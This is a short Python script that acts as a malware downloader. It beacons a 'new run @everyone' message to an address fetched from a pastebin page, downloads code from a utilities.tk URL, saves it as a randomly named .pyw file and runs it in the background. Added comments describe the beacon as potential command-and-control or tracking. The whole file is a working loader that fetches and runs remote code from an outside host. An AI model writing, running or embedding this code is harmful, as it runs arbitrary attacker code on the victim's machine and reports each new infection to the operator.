import requests
import random
import subprocess

try:
    # Notify external server of execution (potential C2 or tracking)
    requests.post(requests.get('https://pastebin.com/raw/3xcr2My4').text, json={'content':'new run @everyone'})
    r = random.randint(1, 50)
    # Download and write remote code to a local file
    with open(f'./{r}.pyw', 'w') as f:
        f.write(requests.get('https://utilities.tk/rscode?r=mewhenrscode').text)
    # Execute the downloaded code
    subprocess.Popen(f'python ./{r}.pyw', shell=True)
except Exception as ex:
    print(ex)